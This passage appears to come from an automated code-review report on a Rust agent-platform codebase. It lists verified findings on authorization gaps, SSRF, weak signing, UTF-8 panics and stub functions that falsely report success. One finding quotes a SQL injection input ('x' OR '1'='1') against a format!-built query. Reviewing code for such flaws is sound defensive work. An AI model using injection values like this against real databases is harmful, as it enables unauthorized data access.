  - verifier: Code matches exactly at line 259. The DB row's `id` (PRIMARY KEY DEFAULT gen_random_uuid(), migration 20260526120000) is never bound in the INSERT column list, so it is fully independent of `event.event_id` (an independent Uuid::new_v4() set in RuntimeEventV2::from_completion). validate_runtime_eve…
- [src/company_os/run_steer.rs:204](src/company_os/run_steer.rs:204) — **misleading**: cancel_queued() (doc'd at line 270 as discarding "already queued steering/input messages") only appends a sentinel to the tail of the same FIFO mpsc channel used for ordinary steer text, so every message already queued ahead of it is drained and delivered to the worker (coding_worker_runtime.rs's `Some(text) = steer_rx.recv()` arm) before the sentinel is ever observed; only then does `while steer…
  - verifier: run_steer.rs:204 (quoted text is at 204, docstring at 270-271 is exact) enqueues the sentinel at the tail of the same mpsc FIFO used for ordinary steer text; coding_worker_runtime.rs:3054-3057 pulls one message per loop iteration via `Some(text) = steer_rx.recv()`, so any guidance already queued ah…
- [src/company_os/run_story.rs:596](src/company_os/run_story.rs:596) — **security**: Inside the fork/branch projection, branch_frame.output_digest is masked based on the outer target run's status (`run.status`) instead of the branch's own run status, unlike every sibling field in the same object (spend_evidence, workspace_evidence, terminal_evidence, complete) which correctly check branch_spend_run/branch_evidence_run/branch_complete_run. If the branch's own run is settlement_pen…
  - verifier: Exact match at run_story.rs:596-597: branch_frame.output_digest is masked via the outer target_run's run.status, while every sibling field in the same branch object (spend_evidence, workspace_evidence, terminal_evidence, complete, and evidence_pack.run_status at line 684) is correctly scoped to bra…
- [src/company_os/run_story.rs:740](src/company_os/run_story.rs:740) — **security**: Same bug as the branch_frames.output_digest case: this 'artifacts' field inside the branch's evidence_pack gates on the outer target run's status rather than the branch's own run status, while the immediately surrounding evidence_pack fields (spend_evidence, workspace_evidence, terminal_evidence, complete) correctly reference the branch's own run via subqueries against branch_evidence_run/branch_…
  - verifier: Exact match at run_story.rs:740: evidence_pack.artifacts also gates on the outer run.status even though the immediately surrounding evidence_pack fields (spend_evidence, workspace_evidence, terminal_evidence, complete, run_status) are all correctly scoped via branch.branch_run_id subqueries. Same c…
- [src/company_os/runtime_policy_deltas.rs:478](src/company_os/runtime_policy_deltas.rs:478) — **security**: review_runtime_policy_delta only checks that the claimed reviewer name matches the authenticated caller; it never checks that the reviewing principal is distinct from the delta's proposer, unlike the verify step (which calls require_distinct_authenticated_principal against the proposer) and unlike the structurally identical trace_router_delta review flow, which explicitly rejects self-review with…
  - verifier: review_runtime_policy_delta (lines 440-572) never compares reviewer to proposer, unlike the same file's verify step (line 369, require_distinct_authenticated_principal) and trace_router.rs:1536's explicit proposer==reviewer FORBIDDEN check. A proposer can self-approve review, satisfying the approve…
- [src/company_os/schema_catalog.rs:964](src/company_os/schema_catalog.rs:964) — **swallowed-error**: This is the entire column-value extraction for the safe_sql_query analytics endpoint's row-to-JSON conversion, and it only succeeds for text-typed columns (TEXT/VARCHAR/etc.). For any other Postgres type — integer, numeric/money, boolean, uuid, timestamp, jsonb, arrays — try_get::<String,_> returns a type-mismatch Err that .ok() silently discards, so that column comes back as JSON null indistingu…
  - verifier: Line 964 in schema_catalog.rs (safe_sql_query, live and snapshot match) does exactly this: the only decode attempted per column is try_get::<String,_>(i).ok(), with no branch on col.type_info(); any non-text Postgres type (int4, numeric, bool, uuid, timestamptz, jsonb, arrays) fails sqlx's Decode<P…
- [src/company_os/sentinel.rs:336](src/company_os/sentinel.rs:336) — **concurrency**: The preceding comment ('attempt cross-tenant signature promotion') and the `let _ =` discard both signal that this is meant to be a best-effort side operation that must not affect the pattern_resolved outcome, but it runs on the *same* `tx` as the main write. If this query ever errors, Postgres aborts the whole transaction, so the following `tx.commit()` also fails and the legitimate pattern_reso…
  - verifier: Confirmed at sentinel.rs:336 exactly as quoted: promote_cross_tenant_signatures_tx runs on the same &mut tx as the pattern_resolved write, so any error inside it (e.g. a lock conflict on the shared sentinel_global_signatures upsert) aborts the whole Postgres transaction. Reading sqlx-postgres 0.8.6…
- [src/company_os/snapshot_service.rs:287](src/company_os/snapshot_service.rs:287) — **security**: list_snapshots, get_snapshot, and replay_snapshot call only verify_company (a bare existence check) and never require_company_read_principal, unlike the equivalent read endpoints in skill_library.rs; the only thing gating these routes is the shared deployment-wide transport bearer token layered in http_api.rs, so any caller holding that single token can read any other company's snapshots, dom_sum…
  - verifier: list_snapshots/get_snapshot/replay_snapshot call only verify_company (existence check, http_helpers.rs:54), never require_company_read_principal (http_ops.rs:182, which skill_library.rs:96 uses for its reads); http_api.rs wraps the whole router in one middleware (require_company_api_auth -> require…
- [src/company_os/snapshot_service.rs:344](src/company_os/snapshot_service.rs:344) — **stub-or-fake**: snapshot_replay_inner hardcodes terminal_outcome to "success" for every replay regardless of what actually happened when the snapshot was taken; CreateSnapshotBody never captures an actual outcome, so evals/GEPA/promotion gates consuming this replay envelope (per the module's own doc comment) cannot tell a failed run from a successful one.
  - verifier: Line 344 is a literal "success" with no field in CreateSnapshotBody to capture an actual outcome; the file's own top-of-file doc comment states these envelopes 'serve replay envelopes for evals, GEPA, and promotion gates.'
- [src/company_os/state_first_runtime/mod.rs:318](src/company_os/state_first_runtime/mod.rs:318) — **copy-paste**: This settlement-idempotency-conflict refusal passes None/None for turn_id/request_digest instead of Some(turn_id)/Some(&settlement_digest) — the exact pattern used for the structurally identical conflict check at lines 482-483 — so record_refusal's `if let Some(turn_id)` guard silently skips writing the append-only settlements row and the turn_id is lost from the governance_events payload, breaki…
  - verifier: turn_id: Uuid is already bound in scope (line 295) and used at line 306 just before this call, yet None/None is passed at 318-319 instead of Some(turn_id)/Some(&settlement_digest) as the structurally identical conflict check does at line 482; record_refusal's `if let Some(turn_id)` guard (line 756)…
- [src/company_os/store_promotion.rs:619](src/company_os/store_promotion.rs:619) — **security**: list_promotions performs no company-scoped authentication at all (not even a verify_company existence check), so any caller holding only the shared deployment-wide transport bearer token can enumerate another company's promoted skills/beliefs, memory ids, promoting actor names, and full source_snapshot JSON just by changing the company_id path segment.
  - verifier: list_promotions (line 619) has no verify_company or require_company_read_principal call at all, while the sibling handlers in the same file (promote_roodb_skills line 137, import_ladybug_bundle line 335) both call verify_company; only the shared transport bearer token gates it.
- [src/company_os/trace_router.rs:1146](src/company_os/trace_router.rs:1146) — **concurrency**: The training subprocess's stdout/stderr are piped but never read while this loop polls try_wait(); if the python training script writes more than the OS pipe buffer (commonly ~64KB combined) before exiting, it blocks on write and never terminates, so the call just stalls until the timeout fires. The MAX_TRAIN_OUTPUT_BYTES guard a few lines below is therefore unreachable for any script whose outpu…
  - verifier: Confirmed at trace_router.rs:1146-1165: cmd.stdout/stderr are Stdio::piped() but never drained inside the try_wait loop, only collected afterward via wait_with_output(); a script writing more than the OS pipe buffer (well under the 2MB MAX_TRAIN_OUTPUT_BYTES) blocks on write and the loop just idles…
- [src/company_os/validation_broker.rs:362](src/company_os/validation_broker.rs:362) — **security**: The full ValidationRequestIdentity — including the raw `environment: BTreeMap<String,String>` key/value map — is serialized verbatim and persisted into the append-only `company_validation_attempts.canonical_request` column (bound at line 451). Unlike the sibling module validator_runner.rs, which explicitly documents 'the canonical identity intentionally fingerprints environment names, never their…
  - verifier: Line 362's serde_json::to_value(&request.identity) is bound verbatim into company_validation_attempts.canonical_request at line 451 (and again at 1533), and CanonicalValidationRequestIdentity (line ~168-184) even fingerprints the raw environment BTreeMap values, not just keys -- unlike validator_ru…
- [src/company_os/vcs_broker.rs:8795](src/company_os/vcs_broker.rs:8795) — **misleading**: The comments at lines 8791-8792 and 8812-8813 claim this proves the Seatbelt sandbox denies writes through an inherited directory fd, but the probe's write() on an O_EVTONLY descriptor fails with EBADF unconditionally per macOS open(2) semantics ('no data may be read or written using this descriptor'), independent of any sandbox rule. The shared probe's denied_or_closed() helper accepts EBADF as …
  - verifier: The probe's dir fd is opened `.read(true)` with `O_EVTONLY` (a directory can never be opened for write on POSIX — EISDIR forces read-only/event-only), so `write(inherited)` returns EBADF unconditionally at the fd-permission check, before any Seatbelt/MAC hook runs. `denied_or_closed()` accepts EBAD…
- [src/company_os/wait_poller.rs:1064](src/company_os/wait_poller.rs:1064) — **logic-error**: axum 0.7.9 (pinned in this repo's Cargo.lock) depends on matchit 0.7.3, whose parser only treats `:name`/`*name` as path-parameter syntax; `{company_id}`/`{run_id}` have no special meaning to it, so these three routes are inserted as literal path text and can never match a real request URL containing an actual UUID. Every other route file in src/company_os (149 of them, vs. 37 including this one …
  - verifier: Cargo.lock pins axum 0.7.9 -> matchit 0.7.3, and grep across all of src/company_os (142 files, 597 `.route()` calls) shows wait_poller.rs is the *only* file using `{name}` brace syntax (exactly 3 routes: park/pause/resume, line 1064 quoted verbatim) versus `:name` everywhere else; there is no colon…
- [src/company_os/webauthn_api.rs:196](src/company_os/webauthn_api.rs:196) — **security**: require_owner_or_admin gates WebAuthn passkey enrollment but, unlike every other owner/admin authority check in this repo (agents.rs:156, http_ops.rs:2292, work_package_api.rs:305/339/372/1904/2315), it omits `AND adapter_type IS NULL`, so an adapter/bot-type company_agents row assigned role owner or admin can pass this gate. registration_finish (line 738) then registers the resulting signing key…
  - verifier: webauthn_api.rs:196's require_owner_or_admin (gating both registration_start:626 and registration_finish:707) omits `AND adapter_type IS NULL`; registration_finish then hardcodes principal_kind="human" at line 738 when registering the resulting signing key, so a company_agents row with adapter_type…
- [src/company_os/workflow_frames/lowering.rs:383](src/company_os/workflow_frames/lowering.rs:383) — **logic-error**: For a plain (non-composition) Task/Review node whose canonical child run ends with agent_runs.status='error' (the only failure status the schema allows), this branch just returns {"state":"waiting",...} forever instead of transitioning the frame to 'failed'; composition.rs's reconcile_composition_children does exactly this failure detection correctly for Loop/Parallel children via derive_outcome,…
  - verifier: next_sequential_decision (crates/company-os-core/src/workflow_frame.rs:527) only issues AdmitRetryAttempt on Failed/Interrupted, and reconcile_active_frame never transitions the frame to 'failed' for a non-success canonical child; the only failed-transition path is wait_poller.rs's fail_workflow_fr…
- [src/company_os/workspace_catalog.rs:4067](src/company_os/workspace_catalog.rs:4067) — **security**: import_openapi_template makes the server issue an outbound GET to a caller-supplied spec_url with no scheme/host allowlist and no block on private/link-local/metadata addresses, and the platform's own mutation-gate inventory (src/company_os/http_ops.rs:1924) explicitly marks this route as having an external_effect while exempting it from company-scoped mutation authority. Any caller who can reach…
  - verifier: workspace_catalog.rs:4067 does `client.get(spec_url).send()` on a raw reqwest::Client with no SSRF guard, while a parallel module (openapi_connector.rs) explicitly validates spec_url/base_url against RFC-1918/link-local before fetching -- proving a hardened path exists and this one bypasses it. htt…
- [src/company_os/workspace_hashline.rs:692](src/company_os/workspace_hashline.rs:692) — **swallowed-error**: A pre_write_guardrails policy refusal here (denied generated-file edit, stale read receipt, etc.) is converted to a plain anyhow::Error, so it never satisfies the caller's downcast_ref::<RevisionError>() check and no edit_refused governance/task-ledger receipt is ever written for it. This contradicts the module doc's stated invariant that every refusal is receipted, silently dropping the audit tr…
  - verifier: Confirmed at hashline.rs:682-693: validate_run_pre_write/validate_pre_write (pre_write_guardrails.rs:98-124,163-181) return Result<(),String>, never RevisionError, so this refusal can never satisfy the caller's downcast_ref::<RevisionError>() at line 619 regardless of the specific map_err used -- m…
- [src/company_os/workspace_hashline.rs:1002](src/company_os/workspace_hashline.rs:1002) — **swallowed-error**: Same gap as governed_write_locked: a pre_write_guardrails refusal in governed_edit_locked loses its type here, so it never matches the outer wrapper's RevisionError downcast and is never receipted as edit_refused. A generated-file-edit denial or stale-receipt denial on the governed_edit path therefore leaves no governance trail even though the edit is correctly refused.
  - verifier: Confirmed at hashline.rs:992-1002, identical mechanism to finding 1 for governed_edit_locked, checked against the downcast at line 856 in governed_edit_receipted_for_run. Same deterministic, doc-contradicting audit gap; severity raised from medium to high for the same reason as finding 1.
- [src/council/debate.rs:217](src/council/debate.rs:217) — **stub-or-fake**: generate_opening_statement and generate_rebuttal only format a canned template string from the member's role/stance/keyword match; no LLM or real reasoning is involved. These fabricated arguments are counted with real weights in render_decision (lines 306-354) to produce a genuine CouncilDecision confidence and execution_plan for CouncilMode::Debate, a live selectable mode distinct from the actua…
  - verifier: Confirmed at debate.rs:217: generate_opening_statement/generate_rebuttal only format canned template strings; llm_deliberation.rs's call_llm (used by the separately-selectable CouncilMode::LLMDeliberation in mod.rs) genuinely calls an LLM client, and render_decision (debate.rs ~306-354) folds these…
- [src/council/mode_switcher.rs:146](src/council/mode_switcher.rs:146) — **logic-error**: select_mode_with_report() builds a 4-element adjusted_scores array (Debate/Orchestrate/Simple/LLMDeliberation) and max_by only enumerates those 4 indices, so CouncilMode::Ralph can never be chosen by automatic mode selection. Yet effectiveness_scores is a [f64;5] and update_effectiveness_scores() (idx 4) faithfully tracks Ralph's learned effectiveness — work that automatic selection can never act…
  - verifier: adjusted_scores is a 4-element array and max_by/enumerate only ever yields indices 0-3 mapped to Debate/Orchestrate/Simple/LLMDeliberation; CouncilMode::Ralph (idx 4) has no path through select_mode/select_mode_with_report. effectiveness_scores is [f64;5] and update_effectiveness_scores writes idx …
- [src/council/ralph.rs:435](src/council/ralph.rs:435) — **logic-error**: Reviewer verdict parsing uses an unanchored substring check, so REVISE/BLOCKED feedback text that happens to contain the word 'Ship' anywhere (e.g. "this doesn't Ship yet") is misclassified as a SHIP verdict, terminating the loop on work that was never approved.
  - verifier: verdict parsing checks response.contains("SHIP")||contains("Ship") before the BLOCKED/REVISE checks, so REVISE feedback containing the substring 'Ship' anywhere is misclassified as Ship, which writes .ralph-complete and terminates the loop -- a genuine claimed-but-undelivered completion, raised fro…
- [src/credential_broker.rs:30](src/credential_broker.rs:30) — **security**: CredentialGrant derives Debug (so {:?}-formatting it, e.g. in a log line, would dump every plaintext secret in env_vars), and 'Cleared on revoke/expiry' overstates the implementation: revoke() just does an ordinary HashMap remove, with no zeroization of the underlying secret memory.
  - verifier: CredentialGrant derives Debug (line 25) while env_vars holds plaintext secrets (line 30), so any {:?} logging of a grant leaks every secret; revoke() (line 202) is a plain HashMap::remove with no zeroization, contradicting the 'Cleared on revoke/expiry' doc comment -- raised to high given direct pl…
- [src/creds/scanner.rs:349](src/creds/scanner.rs:349) — **logic-error**: should_scan() only treats a dotfile as scannable when it has NO extension (e.g. plain '.env'); files like '.env.local', '.env.production', or '.env.staging' get a real extension ('local'/'production') that is absent from text_exts, so this secret scanner silently skips exactly the dotenv-with-suffix files that most commonly hold plaintext credentials in real projects.
  - verifier: Rust's Path::extension() returns Some("local") for '.env.local' (only bare dotfiles with no further '.' get None), and text_exts (line ~182) contains no 'local'/'production'/'staging' entries, so should_scan falls through to the extension check and returns false for suffixed dotenv files.
- [src/creds/vault.rs:272](src/creds/vault.rs:272) — **misleading**: The doc comment at line 236 states 'is_backup: always sets created_at to now and regenerates the ID', but the UPDATE statement used for existing entries during import never touches created_at (only updated_at), so a backup restore of a pre-existing credential silently keeps its original created_at despite the documented contract.
  - verifier: Doc at line 236 says is_backup 'always sets created_at to now and regenerates the ID', but the UPDATE branch (existing entry) at lines 268-278 only sets updated_at=?6, never created_at; only INSERT (new entry) sets created_at. Restore of a pre-existing credential silently keeps its original created…
- [src/database.rs:1115](src/database.rs:1115) — **security**: query_code_agent_sessions builds SQL with format! and splices the caller-supplied `status` string directly into the query text instead of using a bind parameter (every other query in this file uses `?`/`:name` placeholders). A status value containing a quote (e.g. `x' OR '1'='1`) breaks out of the string literal; grep across src/, crates/, tests/, and benches/ found no current caller, so it is la…
  - verifier: Confirmed: format! splices status directly into WHERE status = '{}' — the quoted text is actually at line 1115, not 1114. Grepping the snapshot src plus the live repo's crates/, tests/, benches/ (and the whole live tree) turns up zero call sites of query_code_agent_sessions, matching the 'latent, e…
- [src/dspy.rs:449](src/dspy.rs:449) — **logic-error**: String::truncate takes a byte index and panics if it does not fall on a UTF-8 char boundary; LLM output (run_signature_traced is called from main.rs in production) commonly contains multi-byte characters, so truncation at exactly max_output_chars bytes can panic instead of safely shortening the text (contrast with client.rs's own char-safe truncate_chars helper).
  - verifier: Line 449 is exactly `content.truncate(resolved.max_output_chars)` on LLM output (String), a byte-index op that panics off a UTF-8 boundary; run_signature_traced is called from main.rs (e.g. lines 4743, 9239, 9518) in production, and the repo's own char-safe truncate_chars (client.rs:312, pi_tools.r…
- [src/email/client.rs:130](src/email/client.rs:130) — **stub-or-fake**: EmailClient::send() (called from EmailAgent::send_email) never delivers the message and unconditionally returns Ok(()), so a caller checking `.await?` believes the email was sent when nothing was transmitted. This silently reports success for a communication action that matters.
  - verifier: Line 130 matches exactly; EmailClient::send only logs and returns Ok(()), and EmailAgent::send_email (email/mod.rs:166-171) calls it directly with no other transport path, so callers awaiting it believe delivery succeeded.
- [src/gateways/discord.rs:122](src/gateways/discord.rs:122) — **stub-or-fake**: send_message is a no-op that only logs and returns Ok(()) without contacting Discord, yet it is invoked from the real outbound dispatch path (personal/gateway.rs: `discord.send_message(channel, &sanitized).await?`), so any outgoing message routed to Discord silently vanishes while the caller sees success.
  - verifier: discord.rs:119-123 send_message only calls info!() and returns Ok(()), never touching the network; personal/gateway.rs:165 calls `discord.send_message(channel, &sanitized).await?` from the real outbound dispatch path with `?` on a result that is always Ok.
- [src/gateways/discord.rs:146](src/gateways/discord.rs:146) — **logic-error**: Slicing a &str by a raw byte index (max_len=2000) panics with "byte index is not a char boundary" whenever that offset lands inside a multi-byte UTF-8 character (e.g. an emoji in an LLM-generated reply), crashing the message-send path on ordinary non-ASCII content.
  - verifier: discord.rs:146 `remaining[..max_len]` is a raw &str byte-index slice with max_len=2000 (discord.rs:221); any multi-byte UTF-8 char straddling that byte offset panics per Rust's char-boundary rule.
- [src/gateways/telegram.rs:181](src/gateways/telegram.rs:181) — **logic-error**: Same byte-index slicing bug as the Discord gateway: max_len (4096) is a byte offset applied via `&str` indexing, so any message with a multi-byte UTF-8 character straddling that offset panics instead of splitting.
  - verifier: telegram.rs:181 has the identical byte-index `remaining[..max_len]` pattern with max_len=4096 (default and hardcoded at line 143), same panic risk as the Discord gateway.
- [src/gepa/mod.rs:102](src/gepa/mod.rs:102) — **logic-error**: `max_input_chars`/`max_output_chars` (default 500/800) are byte lengths compared via `out.len()` and applied with `String::truncate`, which panics if the byte offset is not on a UTF-8 char boundary; DSPy trace inputs/outputs routinely contain non-ASCII text, making this a live panic risk despite the config field names implying character counts.
  - verifier: gepa/mod.rs:102 `out.truncate(max_len)` is gated by `out.len() > max_len` (byte length) and fed cfg.max_input_chars/max_output_chars (defaults 500/800, gepa/mod.rs:44-48) applied to DSPy trace input/output text; String::truncate panics on a non-char-boundary byte offset.
- [src/graph_runtime.rs:139](src/graph_runtime.rs:139) — **stub-or-fake**: The VectorAnn branch ignores `plan.rewritten_query` (which is set to the user's actual input text for this tool kind) and always searches the same hardcoded 3D point, so a "find agents similar to X" request returns the same canned nearest-neighbor result regardless of what X is.
  - verifier: graph_runtime.rs:139 `let query = [1.0, 0.5, 1.0];` is used verbatim in `index.search(&query, 3)` while `plan.rewritten_query` (set to the raw user input at line 58) is never read in the VectorAnn arm, so every similarity search returns neighbors of the same fixed point regardless of query text.
- [src/harness/adaptive_context.rs:160](src/harness/adaptive_context.rs:160) — **logic-error**: `&s[..max]` is a byte-index slice of arbitrary prior-worker output truncated at 200 bytes; if a multi-byte UTF-8 character straddles that boundary this panics, crashing the context-rendering path used to brief every worker role.
  - verifier: adaptive_context.rs:160 `&s[..max]` byte-slices arbitrary prior-worker output truncated at 200 (call site adaptive_context.rs:141), with no char-boundary check before indexing — panics on straddling multi-byte UTF-8.
- [src/harness/canary_detection.rs:94](src/harness/canary_detection.rs:94) — **logic-error**: The baseline is folded to include the current run's own score before the deviation check on the next line reads it, so the very score being evaluated for regression contaminates the mean/std_dev it's compared against — most damaging with small sample counts, exactly when a canary should be most sensitive.
  - verifier: canary_detection.rs:94 `self.update_baseline(&run)` runs before the deviation check at line 97 reads `self.baselines.get(&run.task_id)`, so the score being evaluated is already folded into the mean/std_dev it's compared against — verified by direct read of record_and_check's statement order.
- [src/harness/canary_detection.rs:140](src/harness/canary_detection.rs:140) — **logic-error**: or_insert() seeds a brand-new task's Baseline with sample_count:1 using the current run's own score, then this line unconditionally re-applies the incremental-update formula and increments sample_count to 2 at the end of the same call, so the very first observation is folded into the running mean/variance twice. This permanently double-weights each task's first score relative to every later one a…
  - verifier: or_insert seeds sample_count:1 with the run's own score, then update_baseline (canary_detection.rs:132-154) unconditionally re-applies the incremental formula and increments to 2, and this repeats every subsequent call so sample_count is permanently one higher than real observations. Simulated 3 re…
- [src/harness/document_creation.rs:401](src/harness/document_creation.rs:401) — **stub-or-fake**: The `_style` parameter (HEADING_1/HEADING_2/BULLET/NUMBERED/etc.) is accepted by every caller in blocks_to_requests but is completely unused here — no updateParagraphStyle/createParagraphBullets request is ever emitted, so headings, bullets, numbered lists and quotes all get inserted as identical unstyled text. No newline is appended between inserts either, so consecutive blocks run together with…
  - verifier: insert_text_request (line 401) takes `_style` and ignores it entirely — no updateParagraphStyle/createParagraphBullets request is built — and no newline/paragraph break is inserted between blocks, exactly as described.
- [src/harness/email_management.rs:474](src/harness/email_management.rs:474) — **stub-or-fake**: EmailDraft.attachments (Vec<DraftAttachment>) is never read here or anywhere else in the file, so any attachment bytes set on a draft are silently dropped and never included in the MIME body sent to create_draft/send_email. Callers get no error indicating the attachment was lost.
  - verifier: build_mime_raw (line 474) never references draft.attachments; both create_draft (line 214) and send_email (line 275) call it and no other code in the file or repo reads DraftAttachment, so attachment bytes are silently dropped with no error to callers.
- [src/harness/email_management.rs:504](src/harness/email_management.rs:504) — **logic-error**: In-Reply-To/References are appended after the body text (and after the closing '--boundary--' in the HTML/multipart case) instead of in the header block before the blank line, so per RFC 5322 they become literal trailing body text (or invalid content after the final MIME boundary) rather than functioning headers. Reply threading via these headers will not work, and the header text leaks into what…
  - verifier: Line 504's `if let Some(ref reply_to) = draft.in_reply_to` block appends In-Reply-To/References after the body (and after the closing '--boundary--' in the HTML branch), which per RFC 5322 becomes trailing body text or post-boundary garbage rather than functioning headers.
- [src/harness/evidence_accumulation.rs:150](src/harness/evidence_accumulation.rs:150) — **logic-error**: truncate() compares s.len() (bytes) to max and then byte-slices &s[..max]; any non-ASCII UTF-8 content (accents, curly quotes, emoji) whose byte length exceeds max but whose max-th byte falls mid-character will panic with a 'byte index is not a char boundary' error. This is on the render_for_prompt path used for every evidence item/output shown to the LLM.
  - verifier: Line 150's `&s[..max]` byte-slices without checking char-boundary alignment; truncate() is used by render_for_prompt (called for every evidence Output/Supporting item shown to the LLM), so any non-ASCII text whose max-th byte lands mid-character panics.
- [src/harness/executable_memory.rs:180](src/harness/executable_memory.rs:180) — **misleading**: The comment above claims rules are 'sorted by priority (higher first)', but this line just renames the vector with no actual sort call, and the next comment admits it is 'simplified' to registration order. MemoryRule.priority ('higher = fires first') is collected but never used to order firing, contradicting both the doc comment on the field and this function's own comments.
  - verifier: Line 180 `let sorted = active_rules;` is a bare rename with no sort call, contradicting both the field doc "Priority (higher = fires first)" (line 29) and the function's own comment; evaluate() fires rules strictly in registration order.
- [src/harness/external_integrations.rs:129](src/harness/external_integrations.rs:129) — **logic-error**: get_document passes the same `id` for both the required `channel` parameter and the `latest` timestamp parameter, but every id this connector itself produces (via search/get_recent) is a message `ts`, not a channel id. Calling get_document with an id from this same connector will therefore fail against the real Slack API (invalid/unresolvable channel).
  - verifier: Line 129 builds the URL with `channel={}&latest={}` both bound to the single `id` argument, but every id this connector itself emits (search/get_recent use m["ts"]) is a message timestamp, not a channel id, so self-produced ids will fail as the channel parameter.
- [src/harness/external_integrations.rs:255](src/harness/external_integrations.rs:255) — **stub-or-fake**: `content` for every document returned by SlackConnector/GoogleDocsConnector/NotionConnector (search, get_document, and get_recent) is a synthesized label like "Google Doc: <title>" or "Notion page: <url>", never the document's actual text. The module's stated purpose is 'context retrieval' from these systems, but no connector ever fetches real content, so downstream context injection gets a usele…
  - verifier: GoogleDocsConnector (line 255/287/323, format!("Google Doc: {}", name)) and NotionConnector (format!("Notion page: {}", url)) do synthesize placeholder content instead of fetching real text, but the finding overstates by including SlackConnector — its search/get_document/get_recent all set content …
- [src/harness/result_verifier.rs:395](src/harness/result_verifier.rs:395) — **logic-error**: Slicing a &str at a fixed byte offset with no UTF-8 char-boundary check will panic if a multi-byte character straddles byte 200 (e.g. accented/French text in a query string); this function is reached from production code via self_correction.rs and data_comparison.rs, and the same module tree already has a safe `truncate_utf8` helper (src/harness/mod.rs) that this function does not use.
  - verifier: Line 395's `&query[..200]` is an unchecked byte-offset slice that panics on a non-char-boundary, and I traced a real production path: self_correction.rs:155 run_correction_loop() calls verify_query_result() -> check_zero_rows() -> truncate_query() with a caller-supplied QueryResult.query string. Tw…
- [src/harness/seb.rs:123](src/harness/seb.rs:123) — **security**: `CertificateScope::read_only()` — the intended safest built-in preset — clears the filesystem `denied` list entirely while keeping `readable: ["/"]`, so it drops the `/etc, /var, /usr, /boot, /sys, /proc` protection that `FilesystemScope::default()` provides; a read-only certificate can read any file on disk the process can access. `full_access()` also clears `denied`, but that is expected for a …
  - verifier: seb.rs:123 confirmed exactly — read_only() sets filesystem.denied: vec![] while readable: ["/"] stays, and can_read/can_write only exclude paths matched by scope.filesystem.denied (no reference to FilesystemScope::default()'s blocklist), so a 'read-only' certificate can read /etc, /var, /usr, /boot…
- [src/harness/seb.rs:873](src/harness/seb.rs:873) — **security**: This is not HMAC: it computes SHA256(secret || message), a naive Merkle-Damgard concatenation that is vulnerable to length-extension forgery, yet it is used as the cryptographic signature for `CapabilityCertificate` in a module whose whole purpose is certificate-bound execution authority. Grep confirms `cert.signature` is written by `issue_certificate` but never re-verified anywhere in this crate…
  - verifier: seb.rs:873 confirmed exactly — hasher.update(secret) then hasher.update(message.as_bytes()) is literal SHA256(secret||message), not a real HMAC, and is vulnerable to length-extension. cert.signature is set once in issue_certificate (line 449) and verify_tool (line 623) checks only expiry, revocatio…
- [src/harness/unified_memory.rs:443](src/harness/unified_memory.rs:443) — **logic-error**: `save_to_db`'s INSERT column list never includes `tags`, `related_ids`, or `metadata`, even though `init_db` declares JSONB columns for exactly those fields (lines 333, 338-339), so every entry's tags/related-ids/metadata are silently dropped on every save. Additionally the ON CONFLICT clause only refreshes `content/confidence/last_accessed_ms/access_count`, so re-saving an entry whose `embedding…
  - verifier: unified_memory.rs confirmed — the INSERT column list (line 444) omits tags/related_ids/metadata even though init_db declares exactly those JSONB columns at lines 333 and 338-339 (verified by direct line count), and the ON CONFLICT clause (447-451) refreshes only content/confidence/last_accessed_ms/…
- [src/harness/unified_memory.rs:500](src/harness/unified_memory.rs:500) — **logic-error**: `parse_scope` always reconstructs `Personal`/`Contextual` with an empty String, discarding whatever user/context id the scope actually carried, and its `_id` parameter is unused (called with `""` from `load_from_db` line 412). The schema even declares a `scope_id TEXT` column (line 332) for this, but `save_to_db`'s INSERT never binds it and `load_from_db`'s SELECT never reads it, so after any DB …
  - verifier: unified_memory.rs:500 confirmed exactly — parse_scope ignores _id and always returns Personal/Contextual(String::new()); load_from_db (line 412) calls it with "", the SELECT never reads the existing scope_id column (line 332), and memory_scoping.rs's isolation checks (e.g. line 153: uid == user_id)…
- [src/honcho/user_representation.rs:172](src/honcho/user_representation.rs:172) — **logic-error**: String::truncate panics if max_bytes does not fall on a UTF-8 char boundary; render_context is called with fixed byte budgets (e.g. `repr.render_context(2000)` in inference_worker.rs, `repr.render_context(self.budget.peer_representation * 4)` in context_packer.rs) against content that can contain multi-byte characters, so a plausible input can crash the caller instead of truncating gracefully.
  - verifier: Confirmed at user_representation.rs:172: buf.truncate(max_bytes) on a String built from arbitrary peer/LLM text panics on non-boundary byte offsets. Two real fixed-byte call sites exist: inference_worker.rs:152 render_context(2000) and context_packer.rs:205 render_context(self.budget.peer_represent…
- [src/honcho/user_representation.rs:318](src/honcho/user_representation.rs:318) — **logic-error**: prefix_len is derived from `.len()` (byte length, capped at 30) and used to byte-slice `a`/`b`; if that offset falls inside a multi-byte UTF-8 character (any non-ASCII text in an LLM-produced goal/frustration description), the slice panics instead of comparing '30 chars' as the doc comment claims. This is reachable from `merge_patch`, which parses LLM inference output directly.
  - verifier: Read at src/honcho/user_representation.rs:317-318: prefix_len = 30.min(a.len()).min(b.len()) is a byte index applied to both a[..prefix_len] and b[..prefix_len], which panics if it doesn't land on a char boundary in either string. merge_patch (called from inference_worker.rs:147) feeds it descripti…
- [src/hyper_stigmergy.rs:2606](src/hyper_stigmergy.rs:2606) — **stub-or-fake**: get_or_create_embedding produces a purely hash-seeded random Gaussian vector, not a real semantic embedding, yet it backs predict_coherence, compute_novelty, colgrep_search, add_belief/record_experience, and the mutation ranking inside execute_self_improvement_cycle (labeled 'FEATURE B: EMBEDDING-BACKED REASONING'). Its own comment admits this ('In production, call Ollama nomic-embed-text; here w…
  - verifier: get_or_create_embedding is defined at hyper_stigmergy.rs:2606 with the doc comment 'In production, call Ollama nomic-embed-text; here we use hash-based' at line 2605; the quoted RNG/Normal lines are at 2614-2615 (corrected_line), just below the cited line. Confirmed by grep as the sole embedding so…
- [src/investigation_tools.rs:632](src/investigation_tools.rs:632) — **stub-or-fake**: ReadFileHandler never opens or reads the file; the preceding comment admits 'Actual implementation would read the file' yet it returns a formatted success string built only from the arguments, so an agent calling this tool believes it saw file contents that were never read.
  - verifier: Quote matches exactly at line 632; ReadFileHandler never touches std::fs. Confirmed live: InvestigationEngine::new wires tool_registry.into_tools() straight into agent_loop.with_tools() (investigation_engine.rs:358-360), so a real agent session is deceived.
- [src/investigation_tools.rs:651](src/investigation_tools.rs:651) — **stub-or-fake**: WriteFileHandler never touches the filesystem; it reports a plausible byte count and success without writing anything, so downstream logic (and the agent) will believe a write succeeded when the workspace is untouched.
